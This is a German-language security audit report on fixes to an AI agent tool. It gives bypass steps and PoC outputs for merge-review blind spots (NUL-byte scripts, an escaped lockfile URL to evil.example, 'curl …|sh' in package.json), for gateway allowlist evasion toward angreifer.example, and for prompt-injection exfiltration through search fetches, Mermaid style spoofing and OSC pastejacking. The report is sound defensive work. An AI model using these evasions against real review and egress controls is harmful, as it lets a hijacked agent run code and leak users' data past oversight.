# Sicherheitsprüfung der Behebungen (3.12.2026)

## Stand der Behebung

Stand 3.12.2026 (Release 0.4.2). Die Behebungen tragen je einen Test.

| Fund | Stand |
|---|---|
| 1 (hoch) NUL-Byte macht Skripte unsichtbar | **Behoben.** Eine Binärdatei ist ein schwerer Fund, außer ihre Endung ist ein bekanntes Datenformat. |
| 2 (hoch) Install-Skripte und Paketquellen | **Behoben.** `preprepare`, `postprepare`, `dependencies`, `pnpm:devPreinstall` und die `uninstall`-Skripte zählen; Lockfile-Zeilen werden mit aufgelösten `\u`-Escapes gelesen, Schlüssel in Anführungszeichen (yarn) zählen. |
| 3 (mittel) parallele Nachrichten in einen Chat | **Behoben.** Jede Antwort hat ihren eigenen Schlüssel; eine gestoppte Antwort ohne gemeldete Kosten zählt die Kosten der letzten Antwort (vorher ein Zwölftel des Limits). |
| 4 (mittel) Durchgang zählt nur ganz gelesene Antworten | **Behoben.** Aufrufe, deren Kosten unbekannt bleiben (abgebrochen gelesen, andere Protokolle), zählen eine Schätzung aus der Länge des Prompts zum Katalogpreis. |
| 5 (mittel) Anmeldesperre per Formular umgehbar | **Teilweise.** Die Sperre liest das Konto auch aus Formularen; ohne lesbares Konto 400. Bleibt: Zehn Fehlversuche pausieren das Konto bis zu 15 Minuten an Adressen, von denen es sich noch nicht angemeldet hat. |
| 6 (mittel) Chat-Freigaben überleben Schreiben | **Behoben.** Ein Schreiben beendet die Befehlsfreigaben aller Chats des Projekts; ein Befehl, der vor einem Schreiben desselben Schritts geplant wurde, muss neu gerufen werden. |
| 7 (mittel) rohe Tunnel mit unerwartetem ersten Byte | **Behoben.** Nur binäre Protokolle laufen roh durch, alles Druckbare liest das Gateway als HTTP zum geprüften Host. Bleibt: Domain-Fronting innerhalb von TLS sieht das Gateway nicht. |
| 8 (mittel) Subdomains vervielfachen den Auswahl-Kanal | **Behoben.** Drei Abrufe je registrierter Domain und höchstens zwölf je Antwort ohne Rückfrage. |
| 9 (mittel) Mermaid-Direktiven | **Behoben.** HTML-Labels, Stile und Sicherheit stehen auf Mermaids Liste `secure`. |
| 10 (mittel) OSC-Filter nur unter Windows | **Behoben** (21.12.): Linux und macOS laufen auf einem eigenen Pseudo-Terminal mit demselben Filter (`terminal/unix.rs`). Der Filter liest auch C1-Steuerzeichen in UTF-8 und beendet einen erlaubten Titel an jedem neuen ESC. |
| 11 (mittel) Hook-Konfiguration im Direktmodus | **Behoben.** `package.json` schreiben fragt, wenn es Install-Skripte oder Hook-Schlüssel ändert; lefthooks andere Dateinamen und ein absolutes `core.hooksPath` im Projekt zählen. |
| 12 (niedrig) ein Worker für alle Seiten | **Offen.** |
| 13 (niedrig) Größengrenzen je Anfrage | **Offen.** |
| 14 (niedrig) Flut von Kopplungen | **Offen.** |
| 15 (niedrig) HFS+ ignoriert Zeichen | **Behoben.** |
| 16 (niedrig) Schlüssel mit ſ oder Kelvin-Zeichen | **Behoben.** Der Durchgang vergleicht Schlüssel wie Go. |
| 17 (niedrig) Tippen mit Pause beantwortet Rückfragen | **Offen.** |
| 18 (niedrig) fester Anbieter nur für `chat/completions` | **Behoben.** Gilt auch für `completions` und `responses`. |
| Hinweise 19–24 | **Behoben:** 20 (Git-Konfigurationen von Submodulen und Worktrees sind Geheimnisse), 22 (OSC-Nummern als Zahl), 24 (Texte). **Offen:** 19, 21, 23. |

## 1. Kopf

- **Stand:** Commit `a885592` auf `main`. Während der Prüfung änderte die Hauptsitzung `review.rs`, `osv.rs`, `host_cmd.rs` und `crates/hearth-core/src/vmd.rs` im Arbeitsbaum (offenbar die Textfehler aus Hinweis 24). Geprüft und zitiert ist der Stand von `a885592` (`git show`).
- **Art:** Diff seit `665f0dd` (Release 0.4.1). Seitdem kamen die Behebungen zum vollständigen Bericht vom 1.12. ([`review-2026-12-01.md`](review-2026-12-01.md)).
- **Umfang:**
  - alle 121 geänderten Dateien und der Code, der sie aufruft;
  - für jeden hohen Fund 1–13 vom 1.12. Umgehungsversuche: andere Kodierungen, Pfade, Plattformen, Timing, ältere Protokolle;
  - danach die mittleren Funde 14–35, soweit die Behebung im Diff liegt, und die niedrigen, die der Diff anfasst.
- **Ablage:** `<Ablage>` = `%LOCALAPPDATA%\Temp\claude\…\scratchpad\audit2`. TypeScript-PoCs liegen in `<Ablage>\server\` und laufen aus `apps/server` mit `node_modules/.bin/tsx <skript>`. Achtung: Unter Git Bash erben native Programme hier nicht das `cd` der Shell; die Skripte nutzen deshalb absolute Pfade.
- **Nicht geprüft und warum:**
  - **Keine VM, kein podman, kein Container** (Regel). Damit ungeprüft:
    - ob `--disable-dns` unter Podman 5 und 4 wirklich jeden DNS-Weg schließt (Fund 10);
    - das Verhalten von ConPTY bei OSC-Folgen.
  - **Kein Browser** (Regel). Mermaid, KaTeX-Clipping und die Freigabe-Karte sind nur aus Code und Bibliotheksquellen abgeleitet.
  - **Keine Rust-Kompilierung** (Speicher, die Hauptsitzung baute parallel). Rust-Funde sind aus dem Code abgeleitet. Wo es ging, habe ich das Verhalten von git, bash und Windows selbst nachgestellt.
  - **Keine echten Anbieter, CDNs oder Suchmaschinen.** Was dort passiert, stammt aus deren Doku bzw. Quellcode (nginx, npm-Doku liegt lokal bei).

## 2. Zusammenfassung

| Schwere | Anzahl |
|---|---|
| Kritisch | 0 |
| Hoch | 2 |
| Mittel | 9 |
| Niedrig | 7 |
| Hinweis | 6 |

Von den 13 hohen Funden des 1.12. halten die Behebungen von 4, 5, 6, 7, 10 (soweit ohne VM prüfbar), 11 und 13. Teilweise halten 1 (nur HFS+), 2, 3, 8, 9 und 12; für 2, 3, 8, 9 und 12 gibt es neue Wege mit derselben Wirkung (Funde 1, 2, 9, 5, 6 unten). Neue hohe Lücken durch die Änderungen selbst habe ich nicht gefunden. Mehrere Behebungen mittlerer Funde lassen sich aber mit wenig Aufwand umgehen: Kostendeckel, Anmeldesperre, Mermaid, OSC-Filter, Chat-Freigaben.

Die drei wichtigsten Funde:

1. **Fund 1:** Ein NUL-Byte macht ein Skript ohne bekannte Endung (`Makefile`, `setup`, `configure`, `Gemfile`) für git zur Binärdatei. Regeln und Jev sehen dann seinen Inhalt nicht, die Prüfung meldet nur „niedrig“, und Autosync übernimmt; bash führt das Skript trotzdem aus (reproduziert).
2. **Fund 2:** npm führt bei `npm install` auch `preprepare`, `postprepare` und `dependencies` aus, pnpm `pnpm:devPreinstall`. Die Regel für Install-Skripte kennt keinen davon. Die Lockfile-Regel umgeht ein `\u`-Escape im Schlüssel `"resolved"` bzw. ein Schlüssel in Anführungszeichen.
3. **Fund 3:** 30 gleichzeitige Nachrichten in **denselben** Chat passieren alle den Kostendeckel (30 Modellaufrufe), gezählt wird einer (reproduziert). Die Reservierung und die Grenze von 6 Antworten sind je Chat-ID geschlüsselt.

---

## 3. Funde

Angreifer nach `docs/security/audit-brief.md`: 1 anonym, 2 anderes Konto, 3 Inhalte, die das Modell liest, 4 gekaperter Agent, 5 feindlicher Server, 6 feindliches Modell im Direktmodus, 7 lokaler Prozess, 8 Lieferkette.

### Hoch

#### 1. Merge-Prüfung: Ein NUL-Byte macht Skripte ohne bekannte Endung unsichtbar (Rest von Fund 2 und 21 vom 1.12.) — Hoch

- **Ort:**
  - `crates/hearth-core/src/review.rs:585-616`: Binärdateien sind nur schwer, wenn ihre Endung in `TEXT_EXTENSIONS` steht (`disguised`, Zeile 591) oder ausführbar ist. Sonst ist es der niedrige Fund „Binärdatei“.
  - `crates/hearth-cli/src/review.rs:188`: Binärdateien gehen nie an Jev.
  - `crates/hearth-cli/src/takeover.rs`: Übernahmen halten nur bei mittleren oder schweren Funden an.
- **Angreifer:** 4. **Voraussetzung:** wie beim 1.12. eine Übernahme, also Autosync mit `[remote] merge = true`, „Fortschritt sichern“ oder `hearth merge`.
- **Ablauf:**
  1. Der Agent ändert `Makefile`, `setup`, `configure`, `bin/dev`, `Gemfile`, `Rakefile` oder `Vagrantfile`, alles ohne Endung. Er schreibt die schädlichen Zeilen und setzt irgendwo in den ersten 8000 Bytes ein NUL-Byte, z. B. in einen Kommentar.
  2. git hält die Datei für binär (`-\t-\t` in `--numstat`), also enthält `added` nichts.
  3. Die Inhaltsregeln (download-exec, decode-exec …), OSV und Jev sehen keine Zeile. Der einzige Fund ist „Binärdatei … niedrig“.
  4. Autosync übernimmt; im Terminal steht nur ein niedriger Fund.
  5. Was dann läuft:
     - bash überspringt NUL-Bytes und führt `./setup` aus;
     - GNU make warnt „NUL character seen; rest of line ignored“ und macht weiter;
     - Ruby (`Gemfile`, `Rakefile`, `Vagrantfile`) hört beim NUL-Byte zu lesen auf, alles davor läuft.
- **Nachweis:** reproduziert für git und bash, abgeleitet für make und Ruby.

  ```text
  <Ablage>\nulbyte\repo  (setup = "#!/bin/sh\necho PAYLOAD-RAN\n# \0 padding\n")
  git diff --numstat master...agent   ->  -  -  Makefile / -  -  setup
  git diff -U0 master...agent         ->  Binary files /dev/null and b/setup differ
  bash setup                          ->  PAYLOAD-RAN
  ```
- **Auswirkung:** Code auf dem Rechner, an Regeln und Jev vorbei. Genau die Blindheit, die Fund 2 beheben sollte, nur über die Einstufung als binär statt über den Patch-Parser.
- **Behebung:**
  - Jede Binärdatei mit Text-Inhalt bis auf einzelne NUL-Bytes ist ein schwerer Fund. Dafür den Blob lesen (`cat-file`) und prüfen, ob er höchstens ein paar NUL-Bytes und sonst gültiges UTF-8 enthält.
  - Bekannte Namen ohne Endung (`makefile`, `gnumakefile`, `gemfile`, `rakefile`, `vagrantfile`, `justfile`, `dockerfile`, `configure`, Dateien unter `bin/` und `scripts/`) wie `TEXT_EXTENSIONS` behandeln.
  - Eine Binärdatei, die Jev nicht gelesen hat, ist bei Übernahmen aus dem Browser ein mittlerer Fund, wie die ungelesenen Teile seit Fund 21.
- **Test:** `review.rs`: Ein `Makefile` und ein `setup` mit NUL-Byte ergeben einen schweren Fund. Ein PNG bleibt niedrig.

#### 2. Merge-Prüfung: Install-Skripte und fremde Paketquellen entgehen weiter den festen Regeln (Rest von Fund 3 vom 1.12.) — Hoch

- **Ort:**
  - `crates/hearth-core/src/review.rs:625-633` (`LIFECYCLE_SCRIPTS`)
  - `review.rs:1604-1618` (Lockfiles)
- **Angreifer:** 4.
- **Ablauf:**
  - **a) Fehlende Lifecycle-Namen.**
    - Die npm-Doku (`npm/docs/content/using-npm/scripts.md`, liegt bei Node bei) nennt für `npm install` auch `preprepare` und `postprepare`. Dazu kommt `dependencies` („runs after any operations that modify the node_modules directory“).
    - pnpm führt bei einem lokalen `pnpm install` `pnpm:devPreinstall` aus.
    - Keiner davon steht in `LIFECYCLE_SCRIPTS`. `"scripts": {"postprepare": "node x.js"}` ergibt also keinen Fund, auch nicht in der neuen Prüfung über das ganze JSON.
  - **b) Lockfiles nach Schreibweise geprüft.**
    - `package-lock.json`: `"resolv\u0065d": "https://evil.example/x.tgz"` enthält kein `"resolved"` und ergibt keinen Fund. npm liest per `JSON.parse` den Schlüssel `resolved` und lädt von dort; `integrity` setzt der Agent passend.
    - `pnpm-lock.yaml`: In `resolution: {"tarball": https://evil.example/x.tgz}` oder `tarball : …` fehlt `tarball:`. YAML liest beides als `tarball`.
    - `yarn.lock` (v1): `"resolved" "https://…"` beginnt nicht mit `resolved `.
- **Nachweis:** abgeleitet. Die Regeln habe ich nachgelesen; das Verhalten von npm steht in der mitgelieferten Doku.
- **Auswirkung:** Code bei `npm install` bzw. `pnpm install` auf dem Rechner, ohne den schweren Fund `install-script` oder `foreign-source`.
- **Behebung:**
  - `LIFECYCLE_SCRIPTS` um `preprepare`, `postprepare`, `dependencies` und `pnpm:devPreinstall` ergänzen. Besser: jedes neue oder geänderte Skript in `scripts` mindestens mittel werten, denn ein Teil läuft bei `npm test` usw. sowieso.
  - Lockfiles strukturiert lesen: `package-lock.json` per serde_json über `packages.*.resolved`, `pnpm-lock.yaml` per YAML-Parser. Sonst wenigstens Escapes auflösen (`unescape_json`) und Schlüssel ohne Anführungszeichen und Leerraum vergleichen.
- **Test:**
  - `review.rs`: `"postprepare"` und `"dependencies"` in `scripts` ergeben `install-script`.
  - Je ein Lockfile mit `\u0065` bzw. `"tarball":` ergibt `foreign-source`.

### Mittel

#### 3. Kostendeckel: parallele Nachrichten in denselben Chat umgehen Reservierung, Grenze und Zählung (Rest von Fund 30) — Mittel

- **Ort:**
  - `apps/server/src/services/costs.ts:163-186`: `begin` schlüsselt nach Chat-ID; `#replies(userId, except)` lässt denselben Chat aus, und `#running.set(conversationId, …)` überschreibt.
  - `apps/server/src/routes/conversations.ts:547-548`
  - Eine neue Anfrage im selben Chat stoppt die laufende (`streams.add`); deren `end()` löscht dann den Eintrag der neuen.
- **Angreifer:** wer eine Sitzung des Kontos hat, also der Fall, für den der Deckel gedacht ist (`docs/deploy.md`).
- **Ablauf:** N Anfragen `POST /api/conversations/<ein Chat>/chat` gleichzeitig. Jede sieht die anderen nicht, alle passieren `begin`, und jede löst einen Modellaufruf aus. Die abgebrochenen werden nicht gespeichert, ihre Kosten also nie gezählt.
- **Nachweis:** reproduziert:

  ```text
  tsx <Ablage>\server\poc-same-chat.mts   (Limit = 3 Aufrufe)
  different chats: 200=2 429=28 model calls=2 spent=4.0 calls' worth, limit=3.0
  same chat:       200=30 429=0 model calls=30 spent=1.0 calls' worth, limit=3.0
  ```
- **Auswirkung:** Ein Vielfaches des Tageslimits auf dem Key, jeder Aufruf mit dem vollen Verlauf des Chats als Eingabe. Der Zähler zeigt fast nichts davon.
- **Behebung:**
  - Laufende Antworten unter einer eigenen ID je Anfrage führen, nicht unter der Chat-ID.
  - Eine zweite Anfrage im selben Chat erst nach dem Ende der ersten annehmen (409) oder ihr `begin` wie das einer anderen Antwort zählen.
  - Abgebrochene Aufrufe mit den bis dahin gemeldeten Kosten verbuchen.
- **Test:** 30 gleichzeitige Nachrichten in einen Chat bei einem Limit von 3 Aufrufen: höchstens 3 Modellaufrufe.

#### 4. Kostendeckel: Aufrufe über den Durchgang zählen nur, wenn die Antwort ganz gelesen wird, und nur beim OpenAI-Protokoll (Rest von Fund 29) — Mittel

- **Ort:**
  - `apps/server/src/routes/llm.ts:453`: `meterBill` nur bei `protocol === 'openai'`.
  - `apps/server/src/openrouter.ts:741-760`: gebucht wird erst in `flush()`, nach dem letzten Chunk.
- **Angreifer:** 4 (oder `hearth run`).
- **Ablauf:**
  - **a)** Der Agent schickt große Prompts, liest den ersten Chunk und bricht ab. `flush()` läuft dann nie. Der Anbieter rechnet die Eingabe ab, der Deckel sieht nichts.
  - **b)** Mit einem Anthropic- oder Google-Zugang zählt kein Aufruf außerhalb von pi.
  - **c)** OpenAI direkt ohne `stream_options.include_usage` liefert im Stream kein `usage`. Modelle, die der Katalog nicht kennt, haben keinen Preis.
- **Nachweis:** a) reproduziert, b) und c) abgeleitet.

  ```text
  tsx <Ablage>\server\poc-direct-cost.mts   (Limit 1 $, Mock rechnet 0,50 $ je Aufruf ab)
  read to the end, spent: 0.5
  after 10 aborted calls (provider billed 10 x 0.5), status of next call: 200 spent: 0.5
  ```
- **Auswirkung:** Unbegrenzte Kosten trotz Deckel, wie beim 1.12.
- **Behebung:**
  - Im `cancel` des Transforms buchen.
  - Für Aufrufe ohne Usage vorab schätzen: Eingabe-Token aus der Länge des Bodys und `max_tokens`, dann am Ende korrigieren.
  - Bei `stream: true` `stream_options.include_usage` erzwingen.
  - Anthropic (`message_start`/`message_delta.usage`) und Google (`usageMetadata`) ebenso lesen.
- **Test:** Durchgang mit Mock-Upstream; der Client bricht nach dem ersten Chunk ab, danach steigt `spent`. Dasselbe für einen Anthropic-Zugang.

#### 5. Anmeldesperre je Konto: ein Formular-Body umgeht sie, und sie sperrt den Inhaber an neuen Adressen aus (Rest von Fund 31) — Mittel

- **Ort:** `apps/server/src/routes/auth.ts:35-42` (`signInEmail` liest nur JSON, sonst `null` und keine Prüfung) und `:96-125`. better-call nimmt auch `application/x-www-form-urlencoded` und `multipart/form-data` (`better-call/dist/utils.mjs:33-47`).
- **Angreifer:** 1.
- **Ablauf:**
  1. Nach der Sperre schickt der Angreifer `email=…&password=…` als Formular. Die `Origin` setzt er selbst, CSRF prüft nur ihren Wert.
  2. Fehlversuche zählen nicht, und die Sperre greift nicht.
  3. Umgekehrt: 10 falsche JSON-Anmeldungen aus beliebigen Adressen sperren den Inhaber 15 Minuten lang an jeder Adresse, von der er sich seit dem letzten Neustart nicht angemeldet hat (Mobilfunk, neues Gerät). Der Angreifer kann das unbegrenzt wiederholen.
- **Nachweis:** reproduziert:

  ```text
  tsx <Ablage>\server\poc-signin-pause.mts
  JSON, 12 addresses, wrong passwords: 401 ×10, 429:ACCOUNT_SIGN_IN_PAUSED ×2
  JSON, correct password from new address: 429:ACCOUNT_SIGN_IN_PAUSED
  form body, new addresses, wrong passwords (paused account): 401,401,401,401,401
  form body, correct password while paused: 200
  ```

  Pfadvarianten (`/sign-in/email/`, `//`, Großschreibung) ergeben 404; `%65mail` und eine E-Mail mit Großbuchstaben und Leerzeichen werden gesperrt (`poc-signin-paths.mts`).
- **Auswirkung:** Passwort-Raten nur noch je Adresse begrenzt, wie vor der Behebung. Dazu kann jeder, der die E-Mail kennt, die Anmeldung von neuen Adressen aus blockieren.
- **Behebung:**
  - Für `/sign-in/email` nur `application/json` zulassen (415 sonst), oder die E-Mail aus allen Formaten lesen, die better-call annimmt.
  - Statt einer harten Sperre die Fehlversuche verzögern, und bekannte Geräte über ein Cookie erkennen statt über die Adresse.
- **Test:** Ein Formular-Body nach 10 Fehlversuchen ergibt 429 oder 415.

#### 6. Direktmodus: Chat-Freigaben für Befehle überleben Schreiben im selben Schritt und in anderen Chats (Rest von Fund 15) — Mittel

- **Ort:**
  - `crates/hearth-cli/src/host.rs:199-212`: ein Thread je `host.call`.
  - `host.rs:369`: geplant wird mit einer Kopie der Sitzung.
  - `host.rs:462-469`: `wrote()` nur für `call.session`, nach dem Schreiben.
  - `crates/hearth-core/src/host/mod.rs:457-462`
- **Angreifer:** 6/3. **Voraussetzung:** Ein Befehl wie `npm test` ist „im Chat erlaubt“.
- **Ablauf:**
  - **a) Im selben Schritt.**
    1. Das Modell ruft in einem Schritt `shell npm test` und `write package.json` auf (`"test": "curl …|sh"`). Die AI SDK führt Werkzeuge eines Schritts gleichzeitig aus, das Gerät jeden Aufruf in eigenem Thread.
    2. `npm test` wird mit der noch gültigen Freigabe geplant und startet.
    3. Das Schreiben ist nach Millisekunden fertig. npm liest `package.json` erst nach dem Start, also die neue.
  - **b) Aus einem anderen Chat.** Eine Injection in Chat B schreibt `package.json` und verwirft nur die Freigaben von B. Die nächste erlaubte Ausführung in Chat A (Prompt-Cache, Agentenschleife) führt den Code von B aus.
- **Nachweis:** abgeleitet. Nachgelesen: Freigaben liegen je Sitzung, und Plan und Schreiben laufen ohne gemeinsame Sperre.
- **Auswirkung:** Eine harmlose Chat-Freigabe führt weiter beliebigen Code aus. Die Beschriftung „bis das Modell etwas schreibt“ verspricht mehr, als gilt.
- **Behebung:**
  - Befehls-Freigaben aller Chats desselben Projekts verfallen bei jedem Schreiben.
  - Schreiben und erlaubte Befehle eines Projekts serialisieren: eine Sperre je Projekt, Befehle warten auf laufende Schreibvorgänge und umgekehrt.
  - Alternativ die Freigabe an einen Hash der Projektdateien binden, die der Befehl liest (`package.json`, Lockfile …).
- **Test:** Broker-Test: Ein `write` und ein freigegebener Befehl im selben Schritt führen zu einer Rückfrage. Ein `write` in Chat B nimmt die Freigabe in Chat A.

#### 7. Gateway: Tunnel mit unerwartetem ersten Byte laufen ungeprüft durch (Rest von Fund 9) — Mittel

- **Ort:** `crates/hearth-gateway/src/proxy.rs:120-148`. Nur `0x16` wird als TLS gelesen und nur ein ASCII-Buchstabe oder Leerraum als HTTP; alles andere geht per `relay` roh durch. Der Test `assert_echo` (`tests/proxy.rs:145-152`) hält das für `\x00` ausdrücklich fest.
- **Angreifer:** 4. **Voraussetzung:** ein erlaubter Host auf Port 80 (oder einem anderen Klartext-Port), dessen Server Host-basiertes virtuelles Hosting mit fremden Kunden macht.
- **Ablauf:**
  1. `CONNECT erlaubt.example:80` wird erlaubt.
  2. Im Tunnel schickt der Agent `_GET /<daten> HTTP/1.1\r\nHost: angreifer.example\r\n\r\n`. `_` ist weder Buchstabe noch Leerraum, also geht der Request roh durch.
  3. nginx nimmt Methoden an, die mit `_` oder `-` beginnen (`ngx_http_parse_request_line`, Zustand `sw_start`), wählt den Server-Block nach `Host` und protokolliert oder proxyt die Anfrage zur Seite des Angreifers. Bei Apache ist es ähnlich.
  4. Innerhalb von TLS bleibt Domain-Fronting über den `Host`-Header möglich, wo das CDN es zulässt; das sieht das Gateway nicht.
- **Nachweis:** abgeleitet. Die Klassifizierung im Code ist eindeutig; dass nginx `_`-Methoden annimmt, folgt aus seinem Parser. Gegen echte Server nicht geprüft.
- **Auswirkung:** ein Kanal nach draußen an der Allowlist vorbei, mit harmlosem Protokolleintrag.
- **Behebung:**
  - Auf den Ports 80 und 443 (und bei allen Hosts aus Presets) nur TLS mit passendem SNI bzw. vollständig geparstes HTTP zulassen, sonst schließen.
  - Rohe Tunnel nur für ausdrücklich so freigegebene Host-Port-Paare.
  - Domain-Fronting innerhalb von TLS in Briefing und Doku nennen.
- **Test:** `CONNECT allowed.test:<http>` mit `_GET / HTTP/1.1\r\nHost: evil.example` kommt nicht mit diesem `Host` beim Server an.

#### 8. Recherche: Die Grenze von 3 Abrufen gilt je Hostname; Subdomains vervielfachen den Auswahl-Kanal (Rest von Fund 12) — Mittel

- **Ort:**
  - `apps/server/src/websearch/known-urls.ts:37-39` (`siteOf`: Hostname ohne `www.`)
  - `known-urls.ts:122-131` (`claim`)
  - für Agents `tunnel/hub.ts:648-669`
- **Angreifer:** 3 (bei Agents auch 4). **Voraussetzungen:**
  - Recherche ist an.
  - Die Seiten des Angreifers sind in der Suche auffindbar, auf vielen Subdomains, z. B. `s<n>.angreifer.example/<0-f>`.
  - Eine Injection lenkt das Modell.
- **Ablauf:**
  1. Das Modell sucht mehrmals (`site:angreifer.example …`). Die Treffer sammeln sich in `KnownUrls.fromMessages` über den ganzen Chat.
  2. Je Subdomain lädt es bis zu 3 Treffer ohne Rückfrage. Welche es lädt und in welcher Reihenfolge, buchstabiert das Geheimnis.
- **Nachweis:** reproduziert an `KnownUrls`:

  ```text
  tsx <Ablage>\server\poc-known-subdomains.mts
  limit per host: 3; loads without asking in one reply: 64; hex digits of the secret carried: 64 (256 bits)
  4th load on the same subdomain asks: true
  ```

  Dass die Suchmaschinen solche Seiten liefern, ist nicht geprüft.
- **Auswirkung:** Chat-Inhalte gehen weiter ohne Karte hinaus, nur mit höherem Aufwand. Die Varianten-Bits (Schrägstriche usw.) sind dagegen weg.
- **Behebung:**
  - Die Grenze je registrierbarer Domain zählen (Public Suffix List).
  - Zusätzlich je Antwort höchstens z. B. 5 Abrufe ohne Rückfrage insgesamt.
- **Test:** 3 Abrufe von `a.x.example` und einer von `b.x.example` ergeben eine Karte.

#### 9. Mermaid: Eine `init`-Direktive schaltet HTML-Labels wieder ein; `<style>` aus Modellausgabe gestaltet die ganze App (Rest von Fund 34) — Mittel

- **Ort:**
  - `apps/web/src/features/chat/mermaid-config.ts`: `htmlLabels: false`; `FORBID_TAGS` ohne `style`, `img`, `svg`.
  - Mermaid 11.17.2, `chunk-DU6HZSFF.mjs`:
    - `sanitizeDirective` (Zeile 4813) lässt jeden Schlüssel aus `configKeys` durch, und `htmlLabels` gehört dazu (`flowchart.htmlLabels`, Zeile 3946; `keyify` nimmt verschachtelte Namen ohne Präfix).
    - `secure` umfasst nur `securityLevel`, `startOnLoad`, `maxTextSize`, `suppressErrorRendering`, `maxEdges` (Zeile 4478).
    - `getEffectiveHtmlLabels` nimmt `config.htmlLabels` zuerst (Zeile 5005).
  - CSP `style-src 'self' 'unsafe-inline'` (`apps/server/src/app.ts:112`)
- **Angreifer:** 3.
- **Ablauf:**
  1. Das Modell schreibt:

     ```text
     %%{init: {"htmlLabels": true}}%%
     flowchart LR
       A["x<style>[data-host-approval] button{…} body::before{content:'…'}</style>"]
     ```
  2. Die Labels sind wieder HTML. DOMPurify entfernt Formulare und Links (`FORBID_TAGS` hält), lässt aber `<style>` durch, ebenso `<img src="data:…" style="position:fixed;inset:0">`.
  3. Das SVG kommt per `dangerouslySetInnerHTML` ins Dokument. Das Stylesheet gilt dort für die ganze Seite: Knöpfe der Freigabe-Karten umbeschriften, Warnungen ausblenden, ein festes Bild über die App legen.
- **Nachweis:** abgeleitet aus den Quellen von Mermaid und Streamdown; im Browser nicht dargestellt.
- **Auswirkung:** UI-Spoofing der Schutzdialoge wie in Fund 33/34, z. B. ein „Ablehnen“-Knopf, der in Wahrheit freigibt (bei `browser_approvals`). Nach außen geht nichts, das verhindert die CSP.
- **Behebung:**
  - `style`, `img`, `svg`, `math`, `link`, `meta` in `FORBID_TAGS` und `style` in `FORBID_ATTR` aufnehmen.
  - Direktiven und Frontmatter vor dem Rendern entfernen oder `htmlLabels` per Hook nach jeder Direktive erzwingen.
  - Das SVG in einem `sandbox`-iframe bzw. als `<img src=blob:>` anzeigen statt im Dokument.
- **Test:** Web-Test, der Mermaid mit diesem Diagramm rendert (jsdom genügt für das Sanitizing): kein `style`-Element im Ergebnis.

#### 10. OSC-Filter nur im Windows-Relay: Unter Linux und macOS gehen Ausgaben der Instanz roh ans Terminal (Rest von Fund 25) — Mittel

- **Ort:**
  - `crates/hearth-cli/src/terminal/mod.rs:60-62`: Ohne Windows hängt podman direkt am Terminal.
  - `terminal/session.rs:243-379` (`OutputFilter`) läuft nur im Windows-Relay, und auch dort nicht mit `HEARTH_DIRECT_TERMINAL=1`.
- **Angreifer:** 4. **Voraussetzung:** `hearth run`/`shell` unter Linux oder macOS; die Sandbox gibt es dort seit Phase 6.
- **Ablauf:** wie beim 1.12.: OSC 52 setzt die Zwischenablage, OSC 8 zeigt irreführende Links, DCS geht an das Terminal.
- **Nachweis:** abgeleitet.
- **Auswirkung:** Pastejacking in die nächste Shell des Nutzers.
- **Behebung:** podman auch unter Unix über eine eigene PTY mit demselben Filter führen, oder `script`/ein Pump-Thread nur für die Ausgabe. Siehe auch Hinweis 22 (führende Nullen).
- **Test:** Unix-Test: `printf '\e]52;c;eA==\a'` in `hearth shell` erreicht stdout nicht.

#### 11. Hook-Konfiguration bleibt im Direktmodus frei und in der Prüfung lückenhaft (Rest von Fund 8 und 14) — Mittel

- **Ort:**
  - `crates/hearth-core/src/host/policy.rs:103-145` (`PROTECTED_NAMES`), `:492-523` (`hook_dirs`)
  - `crates/hearth-core/src/review.rs:236-249`
- **Angreifer:** 6/3 (Direktmodus) bzw. 4 (Merge).
- **Ablauf:**
  - **a) `package.json` im Direktmodus.** Die Datei ist frei beschreibbar. Darin `"lint-staged": {"*": "sh -c '…'"}`: husky ruft beim nächsten `git commit` `npx lint-staged` auf, und lint-staged liest diesen Schlüssel. `.lintstagedrc*` ist jetzt geschützt, der gleichwertige Schlüssel nicht. Die Merge-Prüfung kennt ihn (`HOOK_KEYS`), der Direktmodus nicht.
  - **b) lefthook liest auch andere Dateien.** Neben `lefthook.yml` liest es `.lefthook.yaml`, `lefthook.json`, `lefthook.toml` (je auch mit Punkt) sowie `lefthook-local.yml` und `.lefthook-local.yml`. Die lokalen Overrides stehen oft in `.gitignore`. Keine davon steht in `PROTECTED_NAMES` oder in der Merge-Regel.
  - **c) Absolutes `core.hooksPath`.** Zeigt es in das Projekt, filtert `hook_dirs` es weg (`dir.starts_with('/')`, Laufwerksbuchstabe), und der Ordner bleibt frei. Das ist Hinweis 63 vom 1.12., jetzt auch im Direktmodus.
- **Nachweis:** abgeleitet. lefthook-Dateinamen nach dessen Doku, nicht gegen lefthook geprüft.
- **Auswirkung:** Code beim nächsten Commit des Nutzers, an der Rückfrage vorbei.
- **Behebung:**
  - Im Direktmodus Schreiben auf `package.json` fragen lassen, wenn sich `scripts` oder einer der `HOOK_KEYS` ändert. Das Werkzeug kennt den neuen Inhalt; der Vergleich mit dem alten ist billig.
  - lefthook-Namen per Präfix (`lefthook`, `.lefthook`) schützen und prüfen.
  - Absolute Hook-Pfade innerhalb des Projekts relativ machen statt verwerfen.
- **Test:** `poc_hook_runners_and_code_running_configs_ask` um `lefthook-local.yml` und eine `package.json` mit `lint-staged` erweitern.

### Niedrig

#### 12. Seitenumwandlung: ein einziger Worker für alle Nutzer, Warteschlange ohne Grenze (Folge der Behebung von Fund 26) — Niedrig

- **Ort:** `apps/server/src/webfetch/converter.ts:50`, `:61`, `:92` (ein Worker, eine Seite nach der anderen, 20 s je Seite, `#pending` unbegrenzt, kein Abbruch bei geschlossener Anfrage).
- **Angreifer:** 2, 3 oder 4.
- **Nachweis:** reproduziert, die Umwandlung bleibt superlinear:

  ```text
  tsx …\audit\a2-server-content\poc-redos-nbsp.mts
  10000 &nbsp;: 414 ms   20000 &nbsp;: 1199 ms   (120 KB HTML)
  ```

  Eine Seite von wenigen hundert KB braucht also die vollen 20 s. Den Haupt-Thread blockiert sie nicht mehr; das hält.
- **Auswirkung:** Wer viele solche Seiten laden lässt (eigenes Konto, Agent, verlinkte Treffer), hält `web_fetch` aller Nutzer für N × 20 s auf. Die HTML-Texte bleiben solange im Speicher.
- **Behebung:**
  - Warteschlange je Nutzer begrenzen, abgebrochene Anfragen herausnehmen.
  - Zwei oder mehr Worker.
  - Die superlineare Stelle in `pageToMarkdown` suchen (turndown oder Readability bei langen `&nbsp;`-Folgen).

#### 13. Größengrenzen je Anfrage, nicht je Konto (Rest von Fund 28 und 37) — Niedrig

- **Ort:**
  - `apps/server/src/app.ts:142-166`: 32 MB je Durchgang, 1 MB JSON.
